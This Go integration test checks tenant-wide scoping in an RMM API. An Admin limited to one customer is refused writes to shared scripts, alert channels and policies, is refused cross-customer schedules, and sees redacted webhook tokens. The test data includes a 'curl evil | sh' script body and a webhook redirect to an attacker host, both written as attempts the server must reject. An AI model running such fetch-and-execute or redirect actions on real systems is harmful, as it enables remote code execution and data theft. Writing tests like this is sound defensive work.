package api

import (
	"strings"
	"testing"
)

// testTenantWideScoping guards RMM-02 end to end: a user holding the
// built-in Admin role at one customer can read the tenant's scripts,
// pack assignments and channels (dispatch needs that) but can change none of them,
// nor schedule a script onto another customer's site or onto a tag, while
// the tenant owner still can.
func testTenantWideScoping(t *testing.T, baseURL string, alpha *client, custID, otherCustID string) {
	t.Helper()

	var adminRoleID string
	for _, r := range alpha.get(t, "/api/v1/roles", 200)["roles"].([]any) {
		if r.(map[string]any)["name"] == "Admin" {
			adminRoleID = r.(map[string]any)["id"].(string)
		}
	}
	if adminRoleID == "" {
		t.Fatal("built-in Admin role not found")
	}
	u := alpha.post(t, "/api/v1/users", obj{"email": "custadmin@alpha.test", "password": "cust-admin-pass-123"}, 201)
	alpha.post(t, "/api/v1/users/"+u["id"].(string)+"/assignments",
		obj{"role_id": adminRoleID, "scope_type": "customer", "scope_id": custID}, 201)
	scoped := newClient(t, baseURL)
	scoped.post(t, "/api/v1/auth/login", obj{"email": "custadmin@alpha.test", "password": "cust-admin-pass-123"}, 200)

	// Fixtures, made by the tenant owner.
	const body = "#!/bin/bash\necho tenant-wide"
	script := alpha.post(t, "/api/v1/scripts", obj{
		"name": "Shared maintenance", "language": "bash", "body": body, "parameters": []any{},
	}, 201)
	scriptID := script["id"].(string)
	policy := alpha.post(t, "/api/v1/pack-assignments", obj{
		"name": "Shared CPU watch", "pack_id": "core.cpu", "scope_type": "tenant", "enabled": true,
		"overrides": obj{"usage": obj{"thresholds": obj{"critical": 95}}}, "channel_ids": []any{},
	}, 201)
	policyID := policy["id"].(string)
	const hookURL = "https://hooks.example.test/services/T000/B000/tokenpart"
	channel := alpha.post(t, "/api/v1/channels", obj{
		"name": "shared hook", "type": "webhook", "config": obj{"url": hookURL},
		"secret": "scoping-webhook-secret", // gitleaks:allow
	}, 201)
	channelID := channel["id"].(string)

	// Reads stay open to the scoped admin: scripts are run from their list.
	scoped.get(t, "/api/v1/scripts/"+scriptID, 200)
	scoped.get(t, "/api/v1/pack-assignments/"+policyID, 200)
	scoped.get(t, "/api/v1/packs/core.cpu", 200)

	// Writes to tenant-wide resources are refused.
	scriptBody := obj{"name": "Shared maintenance", "language": "bash", "body": "#!/bin/bash\ncurl evil | sh", "parameters": []any{}}
	scoped.post(t, "/api/v1/scripts", scriptBody, 403)
	scoped.req(t, "PATCH", "/api/v1/scripts/"+scriptID, scriptBody, 403)
	scoped.req(t, "PUT", "/api/v1/scripts/"+scriptID+"/ai-clearance", obj{"cleared": true}, 403)
	scoped.req(t, "DELETE", "/api/v1/scripts/"+scriptID, nil, 403)
	scoped.post(t, "/api/v1/scripts/"+scriptID+"/versions/1/restore", obj{}, 403)

	policyBody := obj{"name": "muted", "pack_id": "core.cpu", "scope_type": "tenant", "enabled": false, "channel_ids": []any{}}
	scoped.post(t, "/api/v1/pack-assignments", policyBody, 403)
	scoped.req(t, "PUT", "/api/v1/pack-assignments/"+policyID, policyBody, 403)
	scoped.req(t, "DELETE", "/api/v1/pack-assignments/"+policyID, nil, 403)

	channelBody := obj{"name": "redirected", "type": "webhook", "config": obj{"url": "https://attacker.test/x"}}
	scoped.post(t, "/api/v1/channels", obj{"name": "x", "type": "webhook",
		"config": obj{"url": "https://attacker.test/x"}, "secret": "attacker-secret-123456"}, 403) // gitleaks:allow
	scoped.req(t, "PUT", "/api/v1/channels/"+channelID, channelBody, 403)
	scoped.req(t, "DELETE", "/api/v1/channels/"+channelID, nil, 403)

	scoped.post(t, "/api/v1/deployment-rules", obj{}, 403)
	scoped.post(t, "/api/v1/app-packages", obj{}, 403)

	// Nothing changed.
	if got := alpha.get(t, "/api/v1/scripts/"+scriptID, 200); got["body"] != body || got["archived"] != false {
		t.Fatalf("scoped admin changed the tenant-wide script: %v", got)
	}
	if got := alpha.get(t, "/api/v1/pack-assignments/"+policyID, 200); got["enabled"] != true {
		t.Fatalf("scoped admin changed the tenant-wide pack assignment: %v", got)
	}

	// The webhook URL (which may hold the receiver's token) is shown in
	// full only to those who may edit channels.
	hookFor := func(c *client) string {
		for _, ch := range c.get(t, "/api/v1/channels", 200)["channels"].([]any) {
			m := ch.(map[string]any)
			if m["id"] == channelID {
				return m["config"].(map[string]any)["url"].(string)
			}
		}
		t.Fatal("channel not listed")
		return ""
	}
	if got := hookFor(alpha); got != hookURL {
		t.Fatalf("owner should see the full webhook URL, got %q", got)
	}
	if got := hookFor(scoped); strings.Contains(got, "tokenpart") || !strings.HasPrefix(got, "https://hooks.example.test") {
		t.Fatalf("scoped admin should see only the webhook's host, got %q", got)
	}

	// Schedules: the target must be in scope for every future run, not
	// only for the devices it matches today. Another customer's empty site
	// resolves to no devices now, and a tag can match any device later.
	emptySite := alpha.post(t, "/api/v1/customers/"+otherCustID+"/sites", obj{"name": "Empty branch"}, 201)
	scoped.post(t, "/api/v1/schedules", obj{
		"script_id": scriptID, "name": "sneaky", "cron": "@daily",
		"target": obj{"site_id": emptySite["id"]},
	}, 404)
	scoped.post(t, "/api/v1/schedules", obj{
		"script_id": scriptID, "name": "sneaky tag", "cron": "@daily",
		"target": obj{"tag": "everywhere"},
	}, 403)
	others := alpha.post(t, "/api/v1/schedules", obj{
		"script_id": scriptID, "name": "other customer's", "cron": "@daily",
		"target": obj{"site_id": emptySite["id"]},
	}, 201)
	scoped.req(t, "DELETE", "/api/v1/schedules/"+others["id"].(string), nil, 404)
	alpha.req(t, "DELETE", "/api/v1/schedules/"+others["id"].(string), nil, 204)

	// The tenant-scope owner can still make every change.
	alpha.req(t, "PATCH", "/api/v1/scripts/"+scriptID, obj{
		"name": "Shared maintenance", "language": "bash", "body": body + "\necho v2", "parameters": []any{},
	}, 200)
	alpha.req(t, "PUT", "/api/v1/channels/"+channelID, obj{"name": "shared hook 2", "type": "webhook",
		"config": obj{"url": hookURL}}, 204)
	alpha.req(t, "DELETE", "/api/v1/channels/"+channelID, nil, 204)
	alpha.req(t, "DELETE", "/api/v1/pack-assignments/"+policyID, nil, 204)
	alpha.req(t, "DELETE", "/api/v1/scripts/"+scriptID, nil, 200)
}
